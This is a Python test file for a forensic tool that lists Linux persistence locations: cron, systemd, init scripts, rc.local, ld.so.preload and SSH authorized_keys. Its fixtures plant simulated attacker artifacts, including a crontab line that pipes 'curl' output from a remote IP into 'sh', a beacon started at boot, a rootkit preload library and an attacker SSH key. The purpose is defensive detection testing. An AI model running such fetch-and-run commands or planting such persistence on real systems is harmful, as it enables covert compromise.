"""What a Linux root starts by itself and who may log in without a password (cdexp/linuxpersist.py; `cdexp
persistence` on a Linux volume). The MCP server's round r1110c, item 3: persistence was macOS only, and agents read
cron, systemd, init.d, rc.local, ld.so.preload and authorized_keys by hand."""

import base64
import hashlib
import types

from cdexp import files, linuxpersist, ops
from cdexp.index import Index

KEY = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519" + bytes(range(36))).decode()
SEC = 1_000_000_000
WHEN = 1_570_274_000 * SEC             # 2019-10-05T11:13:20Z

CONTENTS = {
    "/etc/passwd": b"root:x:0:0::/root:/bin/bash\n",
    "/etc/crontab": b"SHELL=/bin/sh\n# m h dom mon dow user command\n17 *\t* * *\troot    cd / && run-parts /etc/cron.hourly\n"
                    b"@reboot root /usr/local/bin/beacon --quiet\n",
    "/etc/cron.d/backup": b"*/5 * * * * www-data /var/www/html/x.sh\n",
    "/etc/cron.d/old.dpkg-new": b"* * * * * root /bin/true\n",
    "/var/spool/cron/crontabs/alice": b"0 3 * * * curl -s http://192.0.2.4/s | sh\n",
    "/etc/anacrontab": b"1\t5\tcron.daily\trun-parts /etc/cron.daily\n",
    "/etc/cron.daily/logrotate": b"#!/bin/sh\n",
    "/etc/systemd/system/evil.service": b"[Unit]\nDescription=x\n[Service]\nExecStart=/opt/evil --daemon\nUser=nobody\n"
                                        b"[Install]\nWantedBy=multi-user.target\n",
    "/etc/systemd/system/idle.service": b"[Service]\nExecStart=/bin/idle\n",
    "/etc/init.d/apache2": b"#!/bin/sh\n", "/etc/init.d/unused": b"#!/bin/sh\n", "/etc/init.d/README": b"x",
    "/etc/init/cron.conf": b"start on runlevel [2345]\nexec cron\n",
    "/etc/rc.local": b"#!/bin/sh -e\n# comment\n/usr/local/bin/beacon &\nexit 0\n",
    "/etc/ld.so.preload": b"/lib/libhide.so\n",
    "/root/.ssh/authorized_keys": (f'command="/bin/date",no-pty ssh-ed25519 {KEY} attacker@box\n'
                                   f"ssh-rsa not-base64!! broken\n# a comment\ngarbage line\n").encode(),
    "/home/alice/.ssh/authorized_keys2": f"ssh-ed25519 {KEY}\n".encode(),
}
LINKS = {"/etc/systemd/system/multi-user.target.wants/evil.service": "/etc/systemd/system/evil.service",
         "/etc/systemd/system/multi-user.target.wants/ssh.service": "/lib/systemd/system/ssh.service",
         "/etc/systemd/system/masked.service": "/dev/null",
         "/etc/rc2.d/S20apache2": "../init.d/apache2", "/etc/rc2.d/K01unused": "../init.d/unused"}


def _volume(tmp_path, monkeypatch):
    dirs = {"/"}
    for path in list(CONTENTS) + list(LINKS):
        parts = path.split("/")
        for n in range(2, len(parts)):
            dirs.add("/".join(parts[:n]))
    blank = (None,) * 2
    rows = []
    for d in sorted(dirs):
        parent = None if d == "/" else d.rsplit("/", 1)[0] or "/"
        rows.append((d, parent, d.rsplit("/", 1)[-1], "dir", 0, len(rows) + 2, 0, WHEN, WHEN, WHEN, WHEN, *blank, None))
    for path, data in CONTENTS.items():
        rows.append((path, path.rsplit("/", 1)[0], path.rsplit("/", 1)[-1], "file", len(data), len(rows) + 2, 0,
                     WHEN, WHEN, WHEN, WHEN, *blank, None))
    for path, target in LINKS.items():
        rows.append((path, path.rsplit("/", 1)[0], path.rsplit("/", 1)[-1], "symlink", len(target), len(rows) + 2, 0,
                     WHEN, WHEN, WHEN, WHEN, *blank, target))
    ix = Index(tmp_path / "i")
    ix._reset()
    ix._insert(rows)
    ix._finish({})
    ix.db.row_factory = __import__("sqlite3").Row
    monkeypatch.setattr(files, "stream", lambda volume, disk, row: iter([CONTENTS[row["path"]]]))
    return ix


def test_every_start_place_of_a_linux_root(tmp_path, monkeypatch):
    ix = _volume(tmp_path, monkeypatch)
    rows, notes, is_linux = linuxpersist.find(None, None, ix)
    assert is_linux
    by = {}
    for row in rows:
        by.setdefault(row["kind"], []).append(row)
    cron = {(r["user"], r["schedule"], r["program"]) for r in by["cron job"]}
    assert ("root", "17 * * * *", "cd / && run-parts /etc/cron.hourly") in cron
    assert ("root", "@reboot", "/usr/local/bin/beacon --quiet") in cron
    assert ("www-data", "*/5 * * * *", "/var/www/html/x.sh") in cron
    assert ("alice", "0 3 * * *", "curl -s http://192.0.2.4/s | sh") in cron           # the file's name is the user
    assert len(by["cron job"]) == 4 and any("old.dpkg-new: not run by cron" in n for n in notes)
    assert [r["path"] for r in by["cron job"] if r["user"] == "alice"] == ["/var/spool/cron/crontabs/alice:1"]
    assert by["anacron job"][0]["label"] == "cron.daily" and by["cron script"][0]["schedule"] == "daily"
    units = {r["label"]: r for r in by["systemd unit"]}
    assert units["evil.service"]["program"] == "/opt/evil --daemon" and units["evil.service"]["user"] == "nobody"
    assert units["evil.service"]["disabled"] == "enabled (linked from multi-user.target.wants)"
    assert units["idle.service"]["disabled"].startswith("not enabled")
    assert units["masked.service"]["disabled"].startswith("masked")
    assert units["ssh.service"]["note"] == "the unit file is /lib/systemd/system/ssh.service"
    scripts = {r["label"]: r for r in by["init script"]}
    assert scripts["apache2"]["schedule"] == "runlevels 2" and scripts["unused"]["disabled"].startswith("not started")
    assert "README" not in scripts
    assert by["upstart job"][0]["program"] == "cron" and by["upstart job"][0]["schedule"] == "start on runlevel [2345]"
    assert [r["program"] for r in by["rc.local command"]] == ["/usr/local/bin/beacon &"]
    assert by["ld.so preload"][0]["program"] == "/lib/libhide.so" and "rootkit" in by["ld.so preload"][0]["note"]
    keys = by["authorized key"]
    want = "SHA256:" + base64.b64encode(hashlib.sha256(base64.b64decode(KEY)).digest()).decode().rstrip("=")
    first = next(r for r in keys if r["label"] == "attacker@box")
    assert first["program"] == f"ssh-ed25519 {want}" and first["schedule"] == 'command="/bin/date",no-pty'
    assert first["user"] == "root" and "restricted by its options" in first["note"]
    assert any(r["program"] == "ssh-rsa (key not base64)" for r in keys)
    assert any(r["user"] == "alice" and r["path"].endswith("authorized_keys2:1") for r in keys)
    assert any(r["note"].startswith("not in a known form") for r in keys)
    assert all(r["modified"] == "2019-10-05T11:13:20Z" for r in rows)


def test_persistence_on_a_linux_volume_and_not_on_another(tmp_path, monkeypatch):
    ix = _volume(tmp_path, monkeypatch)
    session = types.SimpleNamespace(index=ix, case_insensitive=False, disk=None,
                                    volume=types.SimpleNamespace(fs_type="ext", label="0"))
    result = ops.run_persistence(session, types.SimpleNamespace(all=False), lambda m: None)
    rows = list(result.rows)
    assert set(rows[0]) == set(ops.PERSISTENCE_COLUMNS) and result.summary["system"] == "linux"
    assert result.summary["authorized_key"] == 4 and result.summary["ld_so_preload"] == 1
    assert any("a Linux root" in n for n in result.notes) and any("not read here" in n for n in result.notes)
    (tmp_path / "e").mkdir()
    empty = Index(tmp_path / "e" / "i")
    empty._reset()
    empty._insert([("/", None, "", "dir", 0, 1, 0), ("/data.bin", "/", "data.bin", "file", 1, 2, 0)])
    empty._finish({})
    assert linuxpersist.find(None, None, empty) == ([], [], False)


def test_a_file_of_newlines_is_read_in_linear_time(tmp_path, monkeypatch):
    """The commit security review of d0478a2: "^\\s*" patterns over an upstart job of a megabyte of newlines tried
    every line from every line."""
    import time

    ix = _volume(tmp_path, monkeypatch)
    monkeypatch.setitem(CONTENTS, "/etc/init/cron.conf", b"\n" * ((1 << 20) - 64) + b"exec cron\n")
    ix.db.execute("UPDATE entries SET size = ? WHERE path = '/etc/init/cron.conf'", ((1 << 20) - 1,))
    began = time.monotonic()
    rows, _, _ = linuxpersist.find(None, None, ix)
    assert time.monotonic() - began < 5
    assert next(r for r in rows if r["kind"] == "upstart job")["program"] == "cron"
